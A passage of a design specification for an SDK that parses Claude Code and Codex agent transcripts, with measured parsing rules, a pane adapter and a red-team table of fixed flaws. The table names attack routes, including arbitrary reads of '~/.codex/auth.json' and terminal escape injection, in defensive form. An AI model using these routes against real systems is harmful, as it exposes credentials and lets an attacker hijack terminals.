  - Parent resolves as `parentUuid ?? logicalParentUuid`; an unresolved parent adopts `headTurn`
    (incrementing `adoptedParents`, healing torn lines or cross-file logical parents).
  - An opener attaches to its parent's turn; if `parentTurn !== headTurn` (`Esc-Esc` rewind or
    branch revival), the active ancestor chain is recomputed and bidirectional `turn` upserts flip
    `liveness: 'active' <-> 'abandoned'`. Non-openers (including late backgrounded tool results and
    interleaved `tool_result` rows) attach to their parent's turn and never move `headTurn`.
  - `compact_boundary` (`parentUuid: null`, `logicalParentUuid`) attaches as a `logical` edge so
    pre-compaction turns stay active and addressable.
- **Streaming `message.id` dedupe & `tool_use`↔`tool_result` pairing:**
  - Merges assistant blocks across `apiBlockIndex: 0..6` using stable item ID
    `<message.id>#<blockIndex>`.
  - Deduplicates token usage by taking **`max` per token field per `message.id`** (monotonic,
    order-independent, safe on aborted trailing chunks; eliminates `agentseq`'s 2x–7x overcount).
  - Pairs `tool_use.id` ↔ `tool_result.tool_use_id` in a map (surviving Claude `2.1.331`
    interleaved `tool_result` rows between chunks of the same `message.id`).
  - Prefers top-level polymorphic `toolUseResult`: structured `stdout`/`stderr` yields
    `streams: 'split'` (otherwise `'merged'`); `<sid>/tool-results/<id>.txt` spillover (up to
    3.45 MB) binds `BlobHandle` with `sourceComplete: true`; text-scraped exit codes carry
    `exitEvidence: 'parsed'`; `interrupted`, `backgroundTaskId`, `bashEditDiff`, and
    `structuredPatch` map directly onto `CommandPhase` and `Artifact`.
- **Subagents, titles, and hook fourth-source:** Subagent files fold independently with their own
  cursors under URI `agent://claude/<sid>/sub/<agentId>` (liveness derived from parent item at
  projection time). Title precedence: `custom-title` > `agent-name` > `ai-title` > `first_prompt` >
  `last-prompt`. Hook payloads enter via `normalizeHookCommand()` with explicit
  `source: 'hook_clipped', sourceComplete: false`.

### 4.2 Codex Thread Adapter (`@nathanmauro/agentlog-node` + `@nathanmauro/agentlog-core/fold`, as built)

Built 2026-11-29 (`core/src/fold/codex.ts`, `node/src/codex/adapter.ts`). Everything below was
measured on this machine's rollouts the same day, not taken from the earlier spec: 260
`rollout-*.jsonl` files (1.50 GB, Codex 0.172.0, 2026-11-22 to 11-26) and a sample of the 4,659
older rollouts Codex keeps compressed as `rollout-*.jsonl.zst` (0.129 to 0.167). Where the old
spec and the data disagreed, the data won; each difference is named.

- **Discovery is rollout-only.** `~/.codex/sessions/YYYY/MM/DD/rollout-*.jsonl` (or
  `$CODEX_HOME`, or the roots given), walked four levels deep and no further, newest first by
  mtime. The SQLite index is not read (deferred, below). A file resolves only when its real
  path is inside its root's `sessions/`, so a rollout symlinked out of the root does not; a
  path is a rollout when its first line is a `session_meta` row. Thread names come from
  `session_index.jsonl` beside `sessions/` (last write per id wins) and outrank a title taken
  from the first prompt. The index cannot tell a name the user gave from one Codex generated,
  so both are `ai`.
- **Each line is `{ timestamp, ordinal, type, payload }`, and `ordinal` is the line's index**
  (260 of 260 files). Row types: `session_meta`, `turn_context`, `world_state`, `response_item`,
  `event_msg`, `token_usage_record`, `compacted`, `inter_agent_communication_metadata`,
  `realtime_item`. Turns are explicit: `event_msg` `task_started` opens one by `turn_id`,
  `task_complete` or `turn_aborted` ends it, and every other row names its turn (`turn_id`, or
  `internal_chat_message_metadata_passthrough.turn_id` on a `response_item`). There is no
  rewind in a rollout, so every turn is `active` and its parent is the turn before it.
- **Identity from the `ordinal === 0` `session_meta` and nothing else.** Its `payload.id` is the
  thread id, equal to the id in the file name in 260 of 260. `payload.session_id` is not: a
  subagent thread carries its parent's (146 of 260 are equal). A later `session_meta` never
  changes identity: it is the copied head of the thread a fork was made from. 106 of 260 files
  (41%; the old spec measured 38%) have one, always at ordinal 1, always a subagent thread with
  `subagent_history_start_ordinal`. Rows with a smaller ordinal are the parent's history; they
  are counted `ignoredKnown` (`inherited`), and no command, turn or usage in them is the child's
  (none of the inherited rows carries an `item_completed` or a `token_usage_record` in the 0.172
  files). A rollout whose own first line is lost gets no identity at all (`unknown`), never the
  copied head's: a test cuts that line off a fork.
- **Lineage.** A thread whose first row names a parent (`parent_thread_id`, or
  `source.subagent.thread_spawn`) is `{ kind: 'subagent', agentId: <its own thread id> }`, and
  its `parent` is the item in the parent's rollout that started it: an `item_completed`
  `SubAgentActivity` of kind `started` naming the child's thread id (114 of 114 resolve to a
  file). A subagent's uri is `agent://codex/<its thread id>`, never `/sub/`: Codex gives it an
  id of its own, `codex resume` takes it, and it can be named without its parent. `ae sessions`
  lists it through its parent, as Claude's are, and `ae commands <parent> --subagents` includes
  its commands. A thread with `forked_from_id` and no parent (a `codex fork`) is
  `{ kind: 'fork', of }` in the model; revision 1 marks `LineageFork` experimental, so the read
  verbs send it as `root` (`promisedSession` in `cli/src/queries.ts`). None of the 260 is such a
  fork; two in a 1-in-5 sample of the compressed files are.
- **Both streams, one item per id.** Codex 0.172 records most things twice, the model's record
  (`response_item`) and the client's (`event_msg` `item_completed`). The old spec's legacy stream
  is real but older than this machine's current files:
  - In 0.172 a command is only in `item_completed` `CommandExecution` (18,917 in the 260 files):
    the model writes JavaScript in an `exec` custom tool call (16,802), which calls
    `tools.exec_command` any number of times, and no call id links a cell to its commands.
  - Before 0.171 a command is a `function_call` named `exec_command` and its
    `function_call_output`, whose text starts with the exec tool's header (`Chunk ID`,
    `Wall time`, `Process exited with code N`, `Original token count`, `Output:`). In a thread
    resumed across the change the client's `CommandExecution` carries the same id as the
    model's `call_id` (303 of 303 shared ids in the mixed files of a 1-in-10 sample), and both
    orders occur: call, client record, output (549) and call, output, client record (13).
  - Every item is keyed by that id, so each is folded once from either stream or both. The
    client's record wins whatever the order: its exit code is `native`, while one read from
    the header is `parsed`, and a model-side output that arrives after it changes nothing.
  - Messages and patches are named by two ids now and then (59 of 1,412 `AgentMessage` items
    carry an id the model's record of them does not, 57 `item-N` and 2 `call_...`, where the
    model's is `msg_...`; 70 of 1,922 `apply_patch` calls have no `FileChange` of the same id).
    Within a turn an item from the other stream that says the same thing (text and phase; the
    files a patch touched, by name) is the same item. A repeat from the same stream never is,
    and waits for its own: the n-th copy one stream gives pairs with the n-th the other gives.
  - "The same thing" is the text the client shows. The model's copy of an answer can end with
    an `<oai-mem-citation>` block (its memory citations) that the client's `AgentMessage`
    strips, and is otherwise the same text (6 answers in the 260 files, 3 of them under two
    ids). The fold strips that trailing block from either stream before it compares or keeps
    the text, so the answer is folded once and `lastCodexAnswer` never shows the markup; a
    model-only thread's answer reads as the client would show it.
  - Counted on real data by `node/test/codex-real.test.mjs`: every command id either stream gives,
    outside a fork's copied history, is folded exactly once and in exactly one turn (18,917 of
    18,917 in the 260 files, and 3,742 of 3,742 in the 60 compressed files it samples, every
    77th of 4,659), and every client `AgentMessage` is one assistant message in its turn, none
    showing citation markup (1,412 of 1,412). The compressed and chunking checks skip, rather
    than pass, on a machine with no file to read.
- **Normalizations, each with a fixture** (`core/test/fixtures/codex/rollouts.mjs`):
  - `["/bin/zsh", "-lc", script]` (or bash, sh, dash, ksh with `-c` or `-lc`) is the command
    `script`; the argv stays in `raw.argv` and its first element in `raw.shell`. Any other argv
    is joined with the quoting a shell would need. 8 of 23,771 sampled commands ran under
    `/opt/homebrew/bin/bash`, the rest under `/bin/zsh`.
  - `file://` uris (every `CommandExecution.cwd`, every `ImageView.path`) are percent-decoded,
    `file://localhost/` included; another host is left as it is. A legacy command's cwd is its
    `workdir` argument, else the turn's `turn_context.cwd`.
  - Rust `{ secs, nanos }` durations are milliseconds; without one, `completed_at_ms -
started_at_ms`.
  - `AgentMessage.phase` is kept (`commentary` 1,236, `final_answer` 412 on the model's stream).
    A turn's `finalAnswerItemId` is its last `final_answer` and never commentary, so a turn of
    commentary only, an aborted one say, has no answer (`lastCodexAnswer` reads the last that
    does). Commentary is a command's `commentaryItemId` only when exactly one command follows
    it, as for Claude; in code mode a cell usually runs several, so most have none.
  - `FileChange.changes` become `file_change` artifacts, `exact`, one per path: `add` is
    `create`, `update` is `modify` (or `rename` with `move_path`) with its unified diff and line
    counts, `delete` is `delete`. A model-side `apply_patch` with no client record gives `glance`
    artifacts read from the patch's `*** Add/Update/Delete File:` headers. The edit itself is a
    `tool_call` of kind `edit`.
  - User text the client injected is never a prompt. Each part of a user message is dropped
    when it starts (after leading white space) with one of the prefixes measured across Codex
    0.129 to 0.172: `# AGENTS.md instructions`, `<environment_context>`, `<turn_aborted>`,
    `<codex_internal_context`, `<recommended_plugins>`, `<in-app-browser-context`,
    `<no retained transcript delta entries>`, `<skill>`, `<heartbeat>`,
    `<guardian_tool_descriptions>`, `<external_codex_`, `<image>`, `</image>`. The old spec's
    `<external_codex_*>` is there; `<realtime_delegation>` (voice), `<codex_delegation>` and
    `<send_user_message_question_reply>` are kept, since a person wrote what they carry. A turn's
    prompt is its first real user text from either stream.
  - Usage is per response: `token_usage_record.usage`, keyed by `response_id`, a response
    reported twice counted once. The cumulative `thread_token_usage` and `token_count` totals are
    never summed, so a fork does not inherit its parent's totals (in the one 0.172 fork checked, a
    child's totals start again anyway). A file with no `token_usage_record` (before it existed) is
    counted from the growth of `token_count` totals, until the first record appears. Codex counts
    cached input inside `input_tokens`; `inputTokens` is the uncached part and `cacheReadTokens`
    the cached, as Claude reports them.
  - The title the agent set with the client's `set_thread_title` tool is `ai`; a subagent's
    nickname and path (`Ada (/root/helper)`) are `agent_name`.
- **Oversized lines.** 911 of the 150,928 lines are over 256 KiB (909 `custom_tool_call_output`,
  2 `function_call_output`; the largest 6.3 MB, where the old spec measured 4.27 MB). They go
  through `slimOversizedLine` (`fold/envelope.ts`), the envelope scanner's slim parse: the row
  with every string over 16 KiB replaced by a `LargeString` holding its decoded length and its
  first KiB, so the fold reads the same shape and never holds the payload. The output is read
  back whole from the line through a `BlobRef`.
- **Output.** A command's output handle points into the line that recorded it:
  `/payload/item/aggregated_output` (and `stdout`/`stderr` when they were recorded apart, in
  older client records), or `/payload/output` for a legacy one, whose header `copy-out` strips.
  The exec tool cuts the middle out of what it hands the model (`…N tokens truncated…`, 517 of
  13,373 sampled legacy outputs); such an output is `sourceComplete: false`. No client record
  carried the marker (0 of 28,250). A legacy command still running when its call returned
  (`Process running with session ID N`) is settled `ok` in the background with that session id.
- **Measured cost.** All 260 files fold in 17 to 19 s (the largest, 64 MB, in 1.1 s), conserve
  every line, and leave nothing `unknown` or `malformed`. `ae sessions --harness codex` reads a
  64 KiB head and a 256 KiB tail per file, as the Claude listing does.
- **Rows read and not modelled** (`ignoredKnown`): `world_state`, `compacted`,
  `inter_agent_communication_metadata`, `realtime_item`, the model's `additional_tools`,
  `configuration_update`, `agent_message` (between agents), `compaction`, tool search and web
  search calls, developer messages, `thread_settings_applied`, `token_count` once records exist,
  and a tool output the client added with no call (`function_call_output` with no `call_id`).
  Anything else is `unknown` and named by type in `ae doctor`, an unknown `item_completed` item
  by its item type. Not seen in any data read and so not built: `patch_apply_end`, `item_started`,
  `local_shell_call` and the older `shell` function.
- **The seam.** `TranscriptSource` (`node/src/claude.ts`, beside the list and doctor types it
  returns) is what the read verbs call on an adapter and nothing more: `listSessions`,
  `resolveSessionPath`, `resolveSessionId`, `loadSession`, `readCommandOutput`, `doctor`, and the
  `harness` it reads. Both adapters implement it. `HarnessSources` (`cli/src/queries.ts`) holds
  both for `ae` and `ae serve`: sessions are merged newest first, a selector that two harnesses
  both resolve names neither, a path goes to the first source that claims the file (Codex
  claims only a rollout, Claude any file, so Claude is asked last), and `doctor --recent N`
  scans the N most recent sessions of both. Nothing in the contract or the wire changed.
- **A listing ranks by last activity, not by mtime.** `mostRecentlyActive`
  (`node/src/listing.ts`) is how both adapters pick their `limit` sessions: candidates come
  newest mtime first, and the scan stops once a file's mtime, plus five minutes of slack, is
  older than the `limit`-th activity found so far. Taking the first `limit` files by mtime let a
  file written by something that is not activity (a rename, a generated title) push out a
  session that was active after it. A session with no stamped activity ranks by its mtime.
- **Observational lock and IPC probe (`owner.ts`): not built.** Codex Desktop holds a `flock` on
  `~/.codex/thread-writer-locks/<tid>.lock`; the probe and every write path (start, steer, resume,
  fork over IPC or the CLI) wait with the rest of §4.2's write side (§7.4).

### 4.3 Herdr Pane Adapter (`@nathanmauro/agentlog-node` — Live Composer)

- **Stack A primary transport (`Herdr.app` + `hc` OpenRPC + `herdr-app`):** Targets the live
  69-session Stack A (`~/.local/state/herdr-core/default/default.sock`; Stack B `Sheprd.app` is
  dormant/optional). Feature-detects RPC methods via `hc schema` / `hello` rather than pinning
  OpenRPC 1.3.2. Supports both persistent framed `hc connect` (stripping `HC_TERMINAL_*`/`HC_SCOPE`
  for default core, ch0 RPC + `events.subscribe` NDJSON) and stateless CLI fallback
  (`hc ls/get/read --json`, `herdr-app ls`, `herdr-app do agent.focus`).
- **Attention clock & per-session append-only logs:** Reads OSC 7501 `Terminal.status`
  (`state`, `app`, `kind: permission|question|auth`, `turn`) and `.labels['herdr.seen']`. Because a
  single shared `attention.json` races across 69 sessions doing read-modify-write, attention
  transitions and seen-marks write to **one append-only NDJSON file per session**
  (`~/.agentic/state/attention/<sid>.ndjson`, `~/.agentic/state/seen/<sid>.ndjson`, folded with
  max). `herdr-core` / hooks stamp writer-side transition timestamps; `Attention.since` carries
  `Clock { ms, evidence, errorMs }`, and PID liveness is cross-checked so a `kill -9` never leaves
  a ghost `working` state past 60s.
- **Time-ranged `Binding` (`bind.ts`):** Produces
  `Binding { slot: SlotUri, session: SessionUri, epoch, fromMs, toMs?, evidence }` where `SlotUri`
  uses one canonical notation (`herdr://<machine>/<addr>`).
  - **Claude (verified 0 open JSONL fds in `lsof`):** Authoritative binding comes from the
    `SessionStart` hook (`{ pid, sessionId, transcriptPath, source /* incl. 'clear' */, slot }`)
    appended to `~/.agentic/state/bindings.ndjson`, cross-checked against
    `~/.claude*/sessions/<pid>.json` (`parkedJobId`-aware).
  - **Codex & Antigravity fallback:** `ulimit -n 256 && lsof -b -w -p <pid> -Fn` checking
    `thread-writer-locks/<uuid>.lock` **before** `argv` (`codex fork <parent>` names the parent in
    `argv`!) and `presence/<uuid>.lock` for Antigravity. PID caches key on `(pid, startTime)` to
    defeat PID reuse.
  - **Routing invariant:** Links to a `/clear`ed `SessionUri` never auto-follow; they resolve
    read-only and expose their `Lineage.continuation` successor. Following a pane subscribes to its
    `SlotUri`.
- **Hybrid composition:** Composes `{ session, binding?, attention }`—never a separate
  `HerdrSession` schema. Plain shells degrade gracefully with `SlotUri` control and zero fabricated
  transcript facts.
- **CAS compare-and-send (`send.ts`):** Enforces compare-and-swap precondition
  `(slot, expectSession, epoch)` AND `attention.state ∈ {'idle', 'done'}` (refusing open permission
  prompts with `prompt_open` so keystrokes never accidentally approve a tool!), preserves
  `herd/send.mjs`'s Claude `@teammate` composer guard, records `sendId` in a short idempotency
  journal, and verifies delivery by matching a new `user` row appended after the pre-send EOF
  bookmark whose **normalized text hash matches the payload** (defeating `ai-title`/telemetry EOF
  false positives). Timeout returns `{ status: 'unconfirmed', sendId }` and never auto-retries.

---

## §5. Council Record (Gemini Neon + Gemini Carbon + Logos Mythos 5.2)

The design passed through four adversarial synthesis stages before freezing: Wave 1 empirical
inventory across all repos and transcripts → parallel Gemini Neon v1 architecture draft (`#13`) and
Gemini Carbon XKCD-927 adoption challenge (`#14`) → Neon+Carbon convergence (`#15`–`#17`) →
independent Logos (`claude-mythos-5-2`) Architecture (`#21`) and Red-Team (`#20`) audits → final
Council Resolution (`#22`–`#25`).

### 5.1 Adopted Critiques (What Changed from v1 Draft to Frozen Spec)

| Source / ID                                | Issue Exposed in v1 Draft                                                                                                                                                                                                                                                                | Structural Change Adopted                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            |
| :----------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Logos Arch #1–#3**                       | `Session`/`CommandItem` mixed facts, derived views, live bindings, and authority; no incremental `FoldEvent` type                                                                                                                                                                        | Split **Facts vs Views** (`CommandFact`/`OutputFact` vs `describeCommand`/`projectOutput`), **Identity vs Location vs Binding** (`SessionFact` + `Attention` + `Binding`, deleted `mode` & wire `sourcePath`), **Description vs Authority** (deleted `CapableSession<C>`/`supports()`); added `Fold<S>` + `FoldEvent`                                                                                                                                                                                                                |
| **Logos Arch F1–F7 & 3 Subtleties**        | Polling/Java spawn overhead; shared `attention.json` race; Safari-centric inline byte cap in core types; non-positional turns; rewind state leak                                                                                                                                         | Added `ae serve --stdio` (no resident daemon); disposable `<= 64 KiB` cursor cache (no 8th SQLite); edge `projectOutput` presets (`row` / `detail` 64Ki UTF-16 units) + LAN sync-copy awareness; time-ranged `Binding` CAS; sound turn-opener rewind model; conservation invariant + 2 property tests                                                                                                                                                                                                                                |
| **Red-Team C1**                            | `BlobRef` with client-supplied paths enabled arbitrary file read (`~/.codex/auth.json`, `tool-results/` symlinks)                                                                                                                                                                        | `BlobRef` strictly server-internal (byte offset + `rowUuid` + `jsonPointer` + `realpath` root confinement); wire uses `BlobHandle { sessionUri, itemId, part }`                                                                                                                                                                                                                                                                                                                                                                      |
| **Red-Team C2**                            | Executor trusted client wire `safety` flags; unbound `approve` could approve a newer prompt; shell `cliFallback` string risked injection                                                                                                                                                 | Wire `invoke` shrunk to `ActionRef { actionId, subject, target, op, stateVersion, approvalItemId?, promptHash?, argsHash }`; server-side `safetyOf(effect)` table + one-time confirm token; `cliArgv: string[]`                                                                                                                                                                                                                                                                                                                      |
| **Red-Team C3**                            | `send` could hit a `/clear`ed session, answer an open permission dialog, double-send on retry, or false-positive on `ai-title` EOF growth                                                                                                                                                | Compare-and-send on `(slot, expectSession, epoch)` + `state ∈ {idle, done}` (`prompt_open` refusal); receipt matches new user row's normalized text hash; at-most-once (`unconfirmed` never retries) + `sendId` journal                                                                                                                                                                                                                                                                                                              |
| **Red-Team C4**                            | `carryState` "later `user` row off-tip" rewind detector broke on interleaved `tool_result`, backgrounded dead-branch completions, and `compact_boundary` (`parentUuid: null`)                                                                                                            | Deleted rewind delta events as truth; active branch = ancestor chain of last main-chain turn-opener (`prompt` + `compact_boundary`); bidirectional `active <-> abandoned` `turn` upserts; chunk-split & cursor-resume property tests                                                                                                                                                                                                                                                                                                 |
| **Red-Team C5**                            | Acquiring `LOCK_EX` to probe Codex Desktop could break Desktop's lock; race window before `codex resume` risked dual-writer corruption                                                                                                                                                   | SDK never writes rollouts and never calls `flock`; observational `owner.ts` (`lsof` + IPC socket) only; legal writes limited to IPC, explicit `fork`, or `copy_only`                                                                                                                                                                                                                                                                                                                                                                 |
| **Red-Team C6**                            | Without explicit parser deletions, SDK becomes parser #21; GPUI VM lacks `URL`/`TextEncoder`; non-Node callers need schema contract                                                                                                                                                      | Added mandatory **Deletion Ledger** (§6), language-only ES2023 `@nathanmauro/agentlog-core` tested with zero host globals, `"schema": "agentic/1"` JSON Schema                                                                                                                                                                                                                                                                                                                                                                                |
| **Red-Team H1–H7**                         | Substring prefilter dropped grepped transcripts; >256KB skip orphaned DAG children; `ESC[201~`/OSC 52/bidi terminal injection; shared `attention.json` races + dead-PID `working`; stale offsets; Claude `lsof` 0 fds; `message.id` usage overcount; `open_location` symlink/flag escape | Depth-0 `"type"` prefilter + oversized-line envelope preservation (**H1**); mandatory `sanitizeDisplayText` on all copy/print paths (**H2**); per-session append-only attention/seen files + PID liveness (**H3**); `(dev, ino, size, headHash)` cursor (**H4**); `SessionStart` hook + `sessions/<pid>.json` binding (**H5**); `max` per-field `message.id` usage dedupe (**H6**); `realpath` worktree-confined `open_location` with `--` (**H7**)                                                                                  |
| **Red-Team M1–M7 & §2.3**                  | UTF-8 string-split offset drift; mixed 0.170/0.171 Codex files; fabricated empty `stderr`; positional `turn.index`; secret leaks on egress; unowned `@agentic/*` scope; lying `whatItIs` & stripped `cd`                                                                                 | Raw `0x0A` byte splitter + corrupt-line skip (**M1**); per-segment `call_id` dual-stream dedupe + globbed `state_*.sqlite` (**M2**); nullable `streams: 'split'\|'merged'` + `sourceComplete` (**M3**); prompt-UUID `turn.id` (**M4**); verbatim local copy, egress-only redaction (**M5**); scoped search / Black Box keeps recall (**M6**); private `@nathanmauro/agentlog-*` scope (**M7**); display-only `whatItIs` (`agent_claim`, no `confidence`/`model`), `effectiveCwd`, `(+N chained)`, separate conservative `riskOf()` (**§2.3**) |
| **Carbon + Neon `#14`–`#16`, `#24`–`#25`** | Function `run()` closures on descriptors couldn't cross IPC/REST; `'herdr'`/`'pty'`/`'t3'` polluted `Harness`; `ae doctor` could cold-read 20.8 GB                                                                                                                                       | Pure JSON `ActionEffect` + `runLocalEffect`; cut `'herdr'`/`'pty'`/`'t3'` from `Harness` & cut `rerun` from v1; flat ergonomic `CommandView`; `ae doctor --recent 25` default                                                                                                                                                                                                                                                                                                                                                        |

### 5.2 Rejected / Modified Critiques (With Explicit Rationale)

| Critique Proposed                                                                               | Council Decision                                                                       | Rationale                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |
| :---------------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **Cut `Harness` to `'claude' \| 'codex'` only** (Red-Team L2 / Neon `#23`)                      | **Rejected — keep `'antigravity'`** (`Harness = 'claude' \| 'codex' \| 'antigravity'`) | `mods/sheaf/commands-feed.mjs` already parses Antigravity transcripts (`antigravity.mjs`). Retiring `sheaf`'s parser under the Deletion Ledger requires `'antigravity'` in the canonical union from Day 1 (Claude adapter ships in Phase 5, Codex next, Antigravity in v1.1). `'herdr'`, `'pty'`, and `'t3'` _were_ cut as requested.                                                                                                                                                                                                                                                 |
| **Drop single-event hook normalizer; force Black Box to wait for Java → `ae` ingest** (Arch §1) | **Modified — keep honest `normalizeHookCommand()`**                                    | Black Box `BashBlock.tsx` has the single largest Command/Output gap today (no `description`, no `stderr`, no Copy buttons). Keeping `normalizeHookCommand()` in `@nathanmauro/agentlog-core`—explicitly tagging `{ source: 'hook_clipped', sourceComplete: false, streams: 'merged' }` so clipped hook rows can never fabricate `totalBytes` or impersonate full transcript facts—unlocks Day-1 SolidJS adoption without blocking on the Java backend migration (Milestone 3).                                                                                                                 |
| **Cut `approve`, `diff`, `resume`, and `shareLink` from v1 entirely** (Arch §4)                 | **Modified — keep in v1 Spec Contract; cut from Phase 5 Prototype**                    | Bosun (`AskUserQuestion`, consent gate) and `herdr-phone` (`prompts.ts`, `files-diff.ts`, `sessions.ts`, hash deep-links) already execute approvals, diffs, resumes, and share links today. Omitting them from the v1 contract forces parallel side-channels. Keeping `approve` (bound to `approvalItemId` + `promptHash`), `diff`, `resume`, `shareLink`, and pure `formatSurfaceLink()` in the spec locks the wire types cleanly while keeping the Phase 5 prototype laser-focused on Claude fold + `ae` CLI (`sessions`, `commands`, `copy-cmd`, `copy-out`, `explain`, `doctor`). |

---

## §6. Deletion Ledger & Adoption Roadmap (Killing XKCD 927)

> **Stop-Loss Tripwire (Logos C6):** If two surface adoptions land with **zero** existing parser
> or presenter files deleted, stop SDK expansion and fix the adoption seam.

|              Milestone              | Target Surface                                                           | Exact Existing Files / Symbols Replaced or Deleted                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       | Immediate Engineer Payoff                                                                                                                                                                                  |
| :---------------------------------: | :----------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
|     **M1** _(Day-1 UX Relief)_      | **Black Box** (`sba-agentic`) & **`herdr-phone`**                        | • **Gut/replace** `~/Developer/proj/sba-agentic/frontend/src/lib/presenters/bash.ts` (77 LOC → ~8-line wrapper over `normalizeHookCommand` + `describeCommand`)<br>• **Upgrade** `sba-agentic/frontend/src/components/events/blocks/BashBlock.tsx`<br>• **Upgrade** `~/Developer/proj/herdr-phone/web/chat-rows.ts:163` (`toolDetail`)                                                                                                                                                                                                                   | Closes the #1 Command/Output split-brain immediately: Black Box gains `whatItIs`, separate `stderr`, `Copy command`, and `Copy output`; `herdr-phone` `toolDetail` gains `Copy command` & `Copy output`.   |
|  **M2** _(Sidebar & Mobile Fold)_   | **Herdr Sidebar** (`sheaf`) & **`herdr-phone`** server                   | • **Delete** `~/Developer/config/herdr-app/mods/sheaf/commands-parse.mjs` (513 LOC lexer lifted into `@nathanmauro/agentlog-core/shell.ts`)<br>• **Replace** Claude/Codex parsing in `~/Developer/config/herdr-app/mods/sheaf/commands-feed.mjs` with `ae serve --stdio` (retire `antigravity.mjs` in v1.1)<br>• **Replace** `~/Developer/proj/herdr-phone/src/chat.ts` & `src/chat-turns.ts` folding once screenshot `BlobHandle` parity is verified                                                                                                             | Retires two largest live JS/TS parsers; eliminates `Buffer` leak in `herdr-phone`; unifies `Esc-Esc` rewind handling and full spillover copy across desktop & phone.                                       |
| **M3** _(Java Ingest & Voice Deck)_ | **Black Box Java** & **Bosun** (`bosun`, `bosun-app`, `session-journey`) | • **Delete/replace** `sba-agentic/.../JsonlTranscriptMessageSource.java` & fragile 10s merge in `frontend/src/lib/sessionTranscript.ts:mergeSessionEvents` via `ae serve --stdio` NDJSON<br>• **Delete/replace** `~/Developer/proj/bosun/src/attach/{transcript,activity,desk}.mjs` parsing & 8×512 KB tail scans<br>• **Unify** 3× PID→session mappers (`bosun/src/attach/herdr-core.mjs`, `bosun-app/remote.mjs`, `bosun/research/session-journey/serve.py`)<br>• **Delete** ad-hoc parsers in `bosun/research/session-journey/{fold,replay,tools}.py` | Black Box upgrades from clipped hooks to complete transcript facts; Bosun gains real command outputs, copyable Bash steps, and O(1) attention clock without 512 KB rescans; kills Python duplicate parser. |
|     **M4** _(CLI & Ops Sweep)_      | **Cockpit Scripts** (`~/Developer/proj/cockpit/`)                        | • **Replace** hand-rolled Claude/Codex JSONL & `state_5.sqlite` parsing across 11+ scripts: `agents/claude/bin/hop`, `scripts/codex-bus`, `cockpit-claude-to-codex`, `cockpit-codex-to-claude`, `cockpit-codex-teleport`, `cockpit-context-guard`, `cockpit-open-tentacles`, `cockpit-link-ledger`, `cockpit-research-index`, `cockpit-retitle-backfill`, `cockpit-explore-metrics`                                                                                                                                                                      | Eliminates 11+ drifting shell/Python parsers via `ae --json`; standardizes `ordinal === 0` Codex identity, `message.id` usage dedupe, and safe lock-aware routing everywhere.                              |

**Explicit Non-Goals (Out of Scope for Deletion):** T3 Code (`statev2.sqlite`) and Codex Desktop
(`app.asar`) are closed external hosts (read/IPC-interfaced only). Cross-corpus semantic and FTS5
recall remains owned by Black Box. `agentseq`, `agent-observatory`, and `mux` remain untouched
unless explicitly scheduled for port later.

---

## §7. Prototype Scope & Verification (Phase 5)

The Phase 5 prototype in `~/Developer/proj/agentic-sdk/` proves every core invariant end-to-end on
real Claude Code transcripts before expanding to Codex, Herdr live composition, and surface
migrations.

### 7.1 Workspace Layout (Zero Runtime Dependencies)

```text
~/Developer/proj/agentic-sdk/
├── package.json              # "private": true, devDeps ONLY: typescript, @types/node
├── pnpm-workspace.yaml
├── tsconfig.base.json / tsconfig.json
├── DESIGN.md                 # This specification
├── LICENSE                   # Apache-2.0, the text from apache.org unchanged
├── contract/                 # the kit: everything a client in any language needs (§3.3.2)
│   ├── agentic-1.schema.json # the published contract for agentic/1; the source
│   ├── frozen/               # every frozen revision, byte for byte (agentic-1.r1.schema.json)
│   ├── vectors/              # validate.json, read.json: golden cases
│   ├── transcripts/          # *.ndjson recorded from the real binary, and their fixture
│   └── kit/replay.py         # a client in Python, standard library only
├── scripts/
│   ├── gen-contract.mjs      # embeds the schema file into the build; --check fails if stale
│   ├── transcripts.mjs       # record | check: the scenarios, the recorder and the replayer
│   ├── contract-coverage.mjs # the coverage gate over what the suite's processes saw
│   ├── mutants.mjs           # pnpm mutants: each named fix broken in turn, a test must fail
│   ├── run-scratch.mjs       # one TMPDIR per test run, removed after it: killed writers leak
│   └── test.mjs              # pnpm test: the suite, then the coverage gate
└── packages/
    ├── core/                 # @nathanmauro/agentlog-core (+ /fold, /contract) — pure language-only ES2023
    │   └── src/{model,uri,sanitize,shell,view,actions}.ts
    │       src/wire.ts                              # the serve envelope (§3.3.1)
    │       src/fold/{events,envelope,claude}.ts
│       src/fold/codex.ts                        # Codex rollouts, both streams (§4.2)
    │       src/contract/{validate,lint,index}.ts    # the profile's validator and linter
    │       src/contract/{read,grease}.ts            # the tolerant reader; grease for responses
    │       src/contract/compat.ts                   # what an addition to a frozen revision is
    │       src/contract/schema.gen.ts               # generated: the schema file and its digest
    │       src/contract/types.gen.ts                # generated: the contract as TypeScript types
    │       src/contract/conformance.ts              # compile-time: hand types == generated types
    ├── node/                 # @nathanmauro/agentlog-node — Node >=24 stdlib only
    │   └── src/{tail,blob,claude,clipboard,index}.ts
    │       src/codex/adapter.ts                     # discovery, list, resolve, load, output (§4.2)
    │       src/authority/execute.ts                 # the gate pipeline (§3.6.1)
    │       src/infra/{provider,terraform,ledger,stack,confirm,planhash}.ts
    │       src/infra/run.ts                         # runIsolated: how a provider binary is run
    └── cli/                  # @nathanmauro/agentlog — `ae` binary ("schema": "agentic/1")
        └── src/cli.ts        # sessions | commands | copy-cmd | copy-out | explain | doctor
            src/queries.ts    # the read verbs' bodies, shared by --json and the wire;
                              # HarnessSources: Codex and Claude read as one (§4.2)
            src/infra.ts      # infra init | plan | apply | revert | drift | log
